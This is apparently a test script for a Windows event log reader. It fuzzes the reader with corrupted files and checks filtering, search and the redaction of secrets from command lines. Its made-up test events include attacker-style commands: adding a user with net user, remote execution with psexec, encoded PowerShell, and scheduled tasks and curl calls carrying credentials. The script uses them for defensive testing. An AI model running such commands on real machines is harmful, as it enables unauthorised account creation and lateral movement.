for (const size of [1, 7, 512, 4096, 65535, 65536, 65537, 100000, 0]) {
  const log = reader.open({ name: "Security.evtx" });
  for (let p = 0; p < several.length;) { const n = size || 1 + random(150000); log.push(several.subarray(p, p + n)); p += n; }
  out.pieces[size || "random"] = JSON.stringify(log.end()) === whole;
}
// The bytes given to push() may be used again by whoever gave them.
{
  const log = reader.open({ name: "Security.evtx" }), piece = new Uint8Array(30000);
  for (let p = 0; p < several.length; p += piece.length) { const n = Math.min(piece.length, several.length - p); piece.set(several.subarray(p, p + n)); log.push(piece.subarray(0, n)); piece.fill(0xee); }
  out.pieces.reused = JSON.stringify(log.end()) === whole;
}

// 4. damage: cut short, not a log at all, a block or an event overwritten, bytes changed at random
const full = JSON.parse(whole).records, blocks = (several.length - 4096) / 65536;
const safely = (bytes, each) => { try { const r = reader.read(bytes, { name: "Security.evtx" }, each); return r === null ? null : { records: r.records, notes: r.notes, events: r.events.length }; } catch (e) { return { threw: String(e && e.stack || e) }; } };
const threw = [];
const cuts = [0, 1, 7, 8, 43, 44, 127, 128, 4095, 4096, 4097, 4096 + 511, 4096 + 512, 4096 + 540, 4096 + 65535, 4096 + 65536, 4096 + 65537, several.length - 1];
for (let i = 0; i < 150; i++) cuts.push(random(several.length));
out.cut = { tried: cuts.length, tooMany: 0, noNote: 0 };
for (const at of cuts) {
  const got = safely(several.subarray(0, at));
  if (got && got.threw) threw.push("cut at " + at + ": " + got.threw);
  else if (at < 8 ? got !== null : got === null) threw.push("cut at " + at + ": " + (got ? "read as a log" : "not read as a log"));
  else if (got) { if (got.records > full) out.cut.tooMany++; if ((at - 4096) % 65536 && !got.notes.some((n) => /ends part-way/.test(n))) out.cut.noNote++; }
}
out.cut.afterTwoBlocks = safely(several.subarray(0, 4096 + 65536 * 2 + 30000));
out.cut.wholeBlocks = safely(several.subarray(0, 4096 + 65536 * 2));
out.cut.headerOnly = reader.read(several.subarray(0, 4096), { name: "Security.evtx" });
out.cut.empty = reader.read(maker.log({ channel: "Security", events: [] }), { name: "Security.evtx" });

out.notALog = { noise: 0, headed: 0 };
for (const n of [0, 5, 100, 4096, 70000, 300000]) {
  const junk = noise(n), got = safely(junk);
  if (got !== null) threw.push("noise of " + n + " bytes: " + JSON.stringify(got)); else out.notALog.noise++;
  // noise that says it is a log, with blocks and events that say they are blocks and events
  const headed = noise(n + 8);
  headed.set([0x45, 0x6c, 0x66, 0x46, 0x69, 0x6c, 0x65, 0]);
  for (let c = 4096; c + 600 < headed.length; c += 65536) { headed.set([0x45, 0x6c, 0x66, 0x43, 0x68, 0x6e, 0x6b, 0], c); for (let r = c + 512; r + 40 < headed.length && r < c + 65536; r += 8 + random(40) * 8) headed.set([0x2a, 0x2a, 0, 0, 64 + random(4) * 8, 0, 0, 0], r); }
  const said = safely(headed, () => {});
  if (!said || said.threw) threw.push("noise with a log's header, " + n + " bytes: " + JSON.stringify(said)); else out.notALog.headed++;
}

{
  // the third block's first eight bytes overwritten: its events are lost, the others are not
  const hurt = several.slice();
  hurt.set(noise(8), 4096 + 65536 * 2);
  out.block = safely(hurt);
  out.blockAlone = reader.read(several.subarray(4096 + 65536 * 2, 4096 + 65536 * 3), {}) === null; // a block by itself is not a log
  const lost = reader.read(several, {}, () => {}).records - out.block.records, start = 4096 + 65536 * 2;
  out.blockLost = lost === Number(several[start + 16] | several[start + 17] << 8) - Number(several[start + 8] | several[start + 9] << 8) + 1;
  // one event's XML overwritten: that event is lost
  const view = new DataView(several.buffer, several.byteOffset), second = 4096 + 512 + view.getUint32(4096 + 512 + 4, true);
  const one = several.slice();
  one.fill(0xff, second + 24, second + 60);
  out.event = safely(one);
  // one event's start overwritten: the reader finds the next one
  const two = several.slice();
  two.fill(0x11, second, second + 8);
  out.eventStart = safely(two);
  // an event's length made far too large, and the block's own account of itself overwritten
  const three = several.slice();
  new DataView(three.buffer).setUint32(second + 4, 0x7ffffff8, true);
  three.fill(0xff, 4096 + 8, 4096 + 128);
  out.eventLength = safely(three);
}

// An event that asks for the same large value thousands of times would take for ever to write out. Made by
// hand from an honest one: every place in its template is pointed at its first value, which is text.
function greedy(events, places, length) {
  const xml = ["EventData", {}, ["Data", {}, { type: "string", value: "L".repeat(length) }], ...Array.from({ length: places }, () => ["Data", {}, { type: "uint8", value: 1 }])];
  const log = maker.log({ events: [...Array.from({ length: events }, (_, i) => ({ id: 1, t: T + i, provider: "Made-Up", xml })), { id: 2, t: T + events, provider: "Made-Up", data: { a: "after" } }] });
  let changed = 0; // each block has the template once, where its first event is
  for (let i = 4096 + 512; i + 4 < log.length; i++) if (log[i] === 0x0d && log[i + 3] === 0x04 && (log[i + 1] | log[i + 2] << 8) === changed % places + 1) { log[i + 1] = 0; log[i + 2] = 0; log[i + 3] = 1; changed++; i += 3; }
  const before = performance.now(), got = safely(log, () => {});
  return { changed, ...got, ms: Math.round(performance.now() - before) };
}
out.greedy = greedy(1, 1500, 8000);      // one event, and the honest one after it is still read
out.greedyBlock = greedy(60, 400, 2000); // a template every event of a block uses: the reader gives up on the block
out.greedyBlock.blocks = Math.round(out.greedyBlock.changed / 400);

// bytes changed at random, anywhere after the file's header
{
  const small = maker.log(typesLog()), before = performance.now();
  let most = 0;
  out.changed = { tried: 0 };
  for (let i = 0; i < 400; i++) {
    const from = i % 2 ? small : several.subarray(0, 4096 + 65536 * 2), hurt = from.slice(), started = performance.now();
    for (let k = 1 + random(i % 5 ? 4 : 60); k > 0; k--) hurt[4096 + random(hurt.length - 4096)] = random(256);
    const got = safely(hurt, i % 3 ? () => {} : undefined);
    if (!got || got.threw) threw.push("bytes changed, try " + i + ": " + JSON.stringify(got));
    most = Math.max(most, performance.now() - started);
    out.changed.tried++;
  }
  out.changed.ms = Math.round(performance.now() - before);
  out.changed.slowest = Math.round(most);
}
out.threw = threw;

// 5. more events than are kept: the newest stay, whatever order the blocks come in. Also how fast it reads.
{
  const old = maker.log(severalBlocks(1000, T)), late = maker.log(severalBlocks(1000, T + 1000000));
  const log = reader.open({ name: "Security.evtx" }), before = performance.now();
  let bytes = 4096;
  log.push(late.subarray(0, 4096));
  log.push(late.subarray(4096)); bytes += late.length - 4096;
  for (let i = 0; i < 210; i++) { log.push(old.subarray(4096)); bytes += old.length - 4096; }
  const got = log.end(), ms = performance.now() - before;
  out.many = { records: got.records, events: got.events.length, notes: got.notes, from: got.from, to: got.to, sorted: got.events.every((e, i) => !i || got.events[i - 1].t <= e.t),
    newest: got.events.filter((e) => e.t >= T + 1000000).length, last: got.events[got.events.length - 1].t, megabytes: Math.round(bytes / 1048576), perSecond: Math.round(bytes / 1048576 / ms * 1000) };
  // and with every value of every event read
  const each = reader.open({ name: "Security.evtx" }, () => {}), started = performance.now();
  each.push(old.subarray(0, 4096));
  for (let i = 0; i < 40; i++) each.push(old.subarray(4096));
  each.end();
  out.many.perSecondEveryValue = Math.round((old.length - 4096) * 40 / 1048576 / (performance.now() - started) * 1000);
}

// 6. what the maker will not write
out.refused = {};
for (const [name, events] of Object.entries({
  large: [{ id: 1, t: T, provider: "Made-Up", data: { a: "L".repeat(40000) } }],
  textFirst: [{ id: 1, t: T, provider: "Made-Up", xml: ["EventData", {}, ["Data", {}, "text ", { type: "uint32", value: 1 }]] }],
  plainValue: [{ id: 1, t: T, provider: "Made-Up", plain: true, xml: ["EventData", {}, ["Data", {}, { type: "uint32", value: 1 }]] }],
  kind: [{ id: 1, t: T, provider: "Made-Up", data: { a: { type: "nonsense", value: 1 } } }],
  sid: [{ id: 1, t: T, provider: "Made-Up", sid: "j.example", data: {} }],
})) { try { maker.log({ events }); out.refused[name] = ""; } catch (e) { out.refused[name] = e.message; } }

// 7. opening one log
// Every made-up secret has this in it, so that one that is shown anywhere is found.
const SECRET = "Zq7-made-up", utf16 = (text) => Buffer.from(text, "utf16le").toString("base64");
const HARMLESS = "Write-Output 'made up'; Get-Date";
const spread = (events) => events.map((e, i) => ({ t: T + i * 60, ...e }));
const lookAt = (log, name) => { const bytes = maker.log({ computer: "FS01.example.test", ...log }); return { read: reader.read(bytes, { name }), look: reader.look(bytes, { name }) }; };
const only = (rows, label) => rows.map((r) => (r.more.find((m) => m.label === label) || {}).value);
out.look = {};
{
  const bytes = maker.log(LOGS["Security.evtx"]), log = reader.look(bytes, { name: "Security.evtx" }), first = log.view({});
  const cells = (v) => v.rows.map((r) => r.cells);
  out.look.security = { title: first.title, columns: first.columns, total: first.total, notes: first.notes, filters: first.filters, keys: Object.keys(first).sort(), cells: cells(first), more: first.rows.find((r) => /^4625/.test(r.cells[1])).more,
    noAsk: JSON.stringify(log.view()) === JSON.stringify(first),
    oldest: cells(log.view({ desc: false, limit: 3 })), byId: cells(log.view({ sort: "id", desc: false, limit: 4 })), byIdDown: cells(log.view({ sort: "id", limit: 2 })), otherSort: JSON.stringify(cells(log.view({ sort: "who" }))) === JSON.stringify(cells(first)),
    page: JSON.stringify(cells(log.view({ offset: 10, limit: 5 }))) === JSON.stringify(cells(first).slice(10, 15)), pastEnd: log.view({ offset: 5000 }).rows.length, noRows: log.view({ limit: 0 }).rows.length, oddAsk: log.view({ offset: -5, limit: "x", q: null, filters: null, sort: 7 }).total,
    picked: (() => { const v = log.view({ filters: { id: ["4624", "4625"] } }); return [v.total, v.filters.find((f) => f.id === "id").options.length, v.filters.find((f) => f.id === "provider").options]; })(),
    pickedBoth: log.view({ filters: { id: ["1102", "4624"], provider: ["Microsoft-Windows-Eventlog"] } }).total, pickedNone: log.view({ filters: { id: ["31337"] } }).filters[0].options.filter((o) => o.value === "31337"),
    q: { address: log.view({ q: "198.51.100.20" }).total, caps: log.view({ q: "RCLONE.CONF" }).total, words: log.view({ q: "failed to sign" }).total, number: log.view({ q: "4732" }).total, name: log.view({ q: "helpdesk2" }).total, nothing: log.view({ q: "nothing has this in it" }).total,
      filtered: log.view({ q: "203.0.113.7", filters: { id: ["4625"] } }).total, counts: log.view({ q: "203.0.113.7" }).filters[0].options } };
  const types = reader.look(kept, { name: "types.evtx" }), all = types.view({ desc: false }), one = all.rows[0];
  out.look.types = { total: all.total, title: all.title, levels: all.filters.find((f) => f.id === "level").options, providers: all.filters.find((f) => f.id === "provider").options.length, first: one.cells, more: one.more, second: all.rows[1].more.slice(0, 4), longest: Math.max(...all.rows.flatMap((r) => r.cells.map((c) => String(c).length))) };
}
{ // logs of their own: what a driver's path looks like, what Defender names, and a script in several parts
  const service = (ImagePath, ServiceType) => ({ id: 7045, provider: "Service Control Manager", sid: "S-1-5-18", data: { ServiceName: "Example", ImagePath, ServiceType, StartType: "demand start", AccountName: "" } });
  const s = lookAt({ channel: "System", events: spread([
    service("\\??\\C:\\Program Files\\Example Tool\\example.sys", "kernel mode driver"), service("\\SystemRoot\\System32\\drivers\\example.sys", "kernel mode driver"), service("system32\\DRIVERS\\example.sys", "kernel mode driver"),
    service("\\??\\C:\\Windows\\Temp\\example driver", "kernel mode driver"), service("C:\\Program Files\\Example Tool\\service.exe -k run", "user mode service"), service("\"C:\\Program Files\\Example Tool\\service.exe\"", "user mode service")]) }, "System.evtx");
  out.look.services = { read: s.read.events.map((e) => [e.path, e.command]), says: s.look.view({ desc: false }).rows.map((r) => r.cells[3]) };
  const threat = (Path, more) => ({ id: 1116, provider: "Microsoft-Windows-Windows Defender", level: 3, data: { "Threat Name": "Made:Up/Example.A", "Severity Name": "High", "Category Name": "Tool", "Detection User": "FS01\\j.example", Path, "Action Name": "Not Applicable", ...more } });
  const d = lookAt({ channel: "Microsoft-Windows-Windows Defender/Operational", events: spread([
    threat("file:_C:\\Users\\Public\\one.exe; file:_C:\\Users\\Public\\two.exe"), threat("containerfile:_C:\\Users\\Public\\tools.zip; file:_C:\\Users\\Public\\tools.zip->inside\\one.exe"),
    threat("CmdLine:_C:\\Users\\Public\\one.exe --go -password " + SECRET), threat("webfile:_C:\\Users\\Public\\got.exe|https://files.example.test/got.exe|pid:4012,ProcessStart:1"), threat("", { "Process Name": "C:\\Users\\Public\\ran.exe" })]) }, "Microsoft-Windows-Windows Defender%4Operational.evtx");
  out.look.threats = { read: d.read.events.map((e) => [e.path, e.command, e.detail]), says: d.look.view({ desc: false }).rows.map((r) => r.cells[3]) };

  const block = (n, of, text, id) => ({ id: 4104, provider: "Microsoft-Windows-PowerShell", level: 3, sid: SID, data: { MessageNumber: n, MessageTotal: of, ScriptBlockText: text, ScriptBlockId: "11111111-aaaa-4bbb-8ccc-00000000000" + id, Path: "C:\\Scripts\\long.ps1" } });
  const p = lookAt({ channel: "Microsoft-Windows-PowerShell/Operational", events: spread([block(2, 3, "Second-", 1), block(1, 3, "First-", 1), block(1, 1, "Alone", 2), block(3, 3, "Third", 1), block(1, 4, "Some-", 3), block(3, 4, "Of-it", 3)]) }, "Microsoft-Windows-PowerShell%4Operational.evtx");
  const v = p.look.view({ desc: false });
  out.look.scripts = { total: v.total, notes: v.notes, cells: v.rows.map((r) => r.cells), text: only(v.rows, "ScriptBlockText"), written: only(v.rows, "Written as"), across: p.look.view({ q: "first-second" }).total, last: p.look.view({ q: "third" }).total };
}
{ // commands with an encoded command, and commands and scripts with a secret in them
  const code = utf16(HARMLESS), withSecret = utf16("net user example " + SECRET + " /add"), start = (command) => ({ id: 4688, provider: AUDIT, level: 0, data: { ...subject, NewProcessName: "C:\\Windows\\System32\\example.exe", CommandLine: command, ParentProcessName: "C:\\Windows\\explorer.exe" } });
  const ways = ["-e", "-ec", "-en", "-enc", "-Enco", "-EncodedCommand", "/enc", "\u2013enc", "-enc:"].map((w) => "powershell.exe -nop " + w + (w.endsWith(":") ? "" : " ") + code);
  const e = lookAt({ channel: "Security", events: spread([...ways, "powershell.exe -enc \"" + code + "\" -nop", "powershell.exe -enc " + withSecret, "example.exe -e " + code.slice(0, 7), "example.exe -Encoding utf8utf8utf8", "powershell.exe -enc " + utf16("x".repeat(3000))].map(start)) }, "Security.evtx");
  const seen = e.look.view({ desc: false }).rows;
  out.look.encoded = { ways: ways.length, read: e.read.events.map((x) => (x.decoded === undefined ? null : x.decoded.length > 100 ? x.decoded.length : x.decoded)), look: only(seen, "Decoded").map((x) => (x === undefined ? null : x.length > 100 ? x.length : x)), found: e.look.view({ q: "made up" }).total,
    cut: [e.read.events[10].command.includes(withSecret), e.read.events[10].command.startsWith("powershell.exe -enc " + withSecret.slice(0, 20))] };
  const old = lookAt({ channel: "Windows PowerShell", events: spread([{ id: 400, provider: "PowerShell", data: ["Available", "None", "\tHostName=ConsoleHost\r\n\tHostVersion=5.1\r\n\tHostId=22222222-aaaa-4bbb-8ccc-000000000001\r\n\tHostApplication=powershell.exe -enc " + code + "\r\n\tEngineVersion=5.1"] }]) }, "Windows PowerShell.evtx");
  out.look.oldLog = [old.read.events[0].decoded, only(old.look.view({}).rows, "Decoded")[0], old.look.view({}).rows[0].cells.slice(1)];

  const secrets = ["example.exe -password " + SECRET, "example.exe /p:" + SECRET + " -u someone", "example.exe --api-key=" + SECRET, "example.exe --token \"" + SECRET + " with a space\"", "net user example " + SECRET + " /add", "net use Z: \\\\fs02\\share " + SECRET + " /user:example",
    "psexec \\\\fs02 -u example -p " + SECRET + " whoami", "curl -u example:" + SECRET + " https://files.example.test/", "curl -H \"Authorization: Bearer " + SECRET + "0123456789\" https://files.example.test/", "7z a -p" + SECRET + " out.7z", "example.exe \"Server=fs02;Password=" + SECRET + ";\"",
    "example.exe https://example:" + SECRET + "@files.example.test/x", "example.exe https://files.example.test/x?sig=" + SECRET, "wmic /node:fs02 /user:example /password:" + SECRET + " os get name", "schtasks /create /ru example /rp " + SECRET + " /tn x"];
  const scripts = ["$password = '" + SECRET + "'", "$s = ConvertTo-SecureString \"" + SECRET + "\" -AsPlainText -Force", "@{ 'X-Api-Key' = '" + SECRET + "' }", "$h.Cookie = \"id=" + SECRET + "\"", "New-Object PSCredential('example', '" + SECRET + "')", "<Password>" + SECRET + "</Password>"];
  const c = lookAt({ channel: "Security", events: spread([...secrets.map(start), { id: 4648, provider: AUDIT, level: 0, data: { ...subject, TargetUserName: "example", Password: SECRET, ProcessName: "C:\\x.exe" } },
    { id: 4698, provider: AUDIT, level: 0, data: { ...subject, TaskName: "\\Example", TaskContent: task("net.exe", "user example &quot;" + SECRET + "&quot; /add") } },
    { id: 4698, provider: AUDIT, level: 0, data: { ...subject, TaskName: "\\Example", TaskContent: task("C:\\example.exe", "-password " + SECRET).replace("</Task>", "<Principals><Password>" + SECRET + "</Password></Principals></Task>") } }]) }, "Security.evtx");
  const w = lookAt({ channel: "Microsoft-Windows-PowerShell/Operational", events: spread(scripts.map((text, i) => ({ id: 4104, provider: "Microsoft-Windows-PowerShell", sid: SID, data: { MessageNumber: 1, MessageTotal: 1, ScriptBlockText: text, ScriptBlockId: "id" + i, Path: "" } }))) }, "Microsoft-Windows-PowerShell%4Operational.evtx");
  const shown = [c, w].map((x) => [JSON.stringify(x.read), JSON.stringify(x.look.view({}))]).flat();
  out.look.hidden = { events: secrets.length + scripts.length + 3, leaks: shown.map((s) => s.split(SECRET).length - 1), hidden: shown.map((s) => s.split("(hidden)").length - 1 >= 6), found: c.look.view({ q: SECRET }).total + w.look.view({ q: SECRET }).total, commands: c.read.events.slice(0, 5).map((x) => x.command) };
  const kept = ["powershell -ExecutionPolicy Bypass -File C:\\x.ps1", "example.exe -Password $secret", "net user example * /add", "net use \\\\fs02\\share /user:example", "build.exe /p:Configuration=Release", "ssh -p 22 example@fs02"];
  out.look.notHidden = lookAt({ channel: "Security", events: spread(kept.map(start)) }, "Security.evtx").read.events.map((x) => x.command).filter((x, i) => x !== kept[i]);
}
{ // the numbers by which a log is chosen: more kinds of event than the list shows, and the largest page
  const events = Array.from({ length: 1300 }, (_, i) => ({ id: 100 + i % 90, t: T + i, provider: "Made-Up-" + i % 3, level: i % 5 + 1, data: { n: i } }));
  const log = reader.look(maker.log({ channel: "Application", computer: "FS01", events }), { name: "Application.evtx" }), v = log.view({ limit: 5000 }), last = log.view({ filters: { id: ["189"] }, limit: 1 });
  out.look.many = { total: v.total, rows: v.rows.length, ids: v.filters[0].options.length, keeps: last.filters[0].options.some((o) => o.value === "189"), levels: v.filters[1].options, sorted: v.filters[0].options.every((o, i, a) => !i || a[i - 1].n >= o.n) };
}
{ // damage: whatever the bytes, look says null or answers, and never takes long
  const got = { tried: 0, threw: [], slowest: 0, bad: 0 };
  const open = (bytes, say) => {
    const started = performance.now();
    got.tried++;
    try {
      const log = reader.look(bytes, { name: "Security.evtx" });
      if (log) for (const ask of [{}, { q: "system32" }, { sort: "id", desc: false, offset: 3, limit: 50 }]) { const v = log.view(ask); if (v.rows.length > v.total) throw new Error("more rows than there are"); if (v.rows.some((r) => r.more.some((m) => m.label === "Damaged"))) got.bad++; JSON.stringify(v); }
      return log;
    } catch (e) { got.threw.push(say + ": " + (e && e.stack || e)); } finally { got.slowest = Math.max(got.slowest, performance.now() - started); }
  };
  for (const n of [0, 5, 100, 4096, 70000]) if (open(noise(n), "noise")) got.threw.push("noise was opened as a log");
  for (const at of cuts.slice(0, 60)) open(several.subarray(0, at), "cut at " + at);
  const small = maker.log(typesLog());
  for (let i = 0; i < 200; i++) { const hurt = (i % 2 ? small : several.subarray(0, 4096 + 65536)).slice(); for (let k = 1 + random(i % 5 ? 4 : 60); k > 0; k--) hurt[4096 + random(hurt.length - 4096)] = random(256); open(hurt, "bytes changed, try " + i); }
  const xml = ["EventData", {}, ["Data", {}, { type: "string", value: "L".repeat(2000) }], ...Array.from({ length: 400 }, () => ["Data", {}, { type: "uint8", value: 1 }])], asks = maker.log({ events: Array.from({ length: 60 }, (_, i) => ({ id: 1, t: T + i, provider: "Made-Up", xml })) });
  for (let i = 4096 + 512, n = 0; i + 4 < asks.length; i++) if (asks[i] === 0x0d && asks[i + 3] === 0x04 && (asks[i + 1] | asks[i + 2] << 8) === n % 400 + 1) { asks[i + 1] = 0; asks[i + 2] = 0; asks[i + 3] = 1; n++; i += 3; }
  const log = open(asks, "asks for too much");
  got.asks = log ? [log.view({}).total, log.view({ q: "nowhere" }).notes.length > 0] : null;
  got.empty = reader.look(maker.log({ channel: "Security", events: [] }), { name: "Security.evtx" }).view({});
  got.slowest = Math.round(got.slowest);
  out.look.damage = got;
}
{ // a large log: the blocks of one many times over
  const one = maker.log(severalBlocks(1500, T)), blocks = one.subarray(4096), times = 60, large = new Uint8Array(4096 + blocks.length * times);
  large.set(one.subarray(0, 4096));
  for (let i = 0; i < times; i++) large.set(blocks, 4096 + i * blocks.length);
  const clock = (f) => { const s = performance.now(), r = f(); return [r, Math.round(performance.now() - s)]; };
  const [log, opened] = clock(() => reader.look(large, { name: "Security.evtx" })), [v, first] = clock(() => log.view({})), [, page] = clock(() => log.view({ offset: 45000 })), [found, search] = clock(() => log.view({ q: "prog1499.exe" })), [, again] = clock(() => log.view({ q: "prog1499.exe", desc: false }));
  out.look.large = { megabytes: Math.round(large.length / 1e6), total: v.total, found: found.total, ms: { opened, first, page, search, again } };
}

process.stdout.write(JSON.stringify(out));
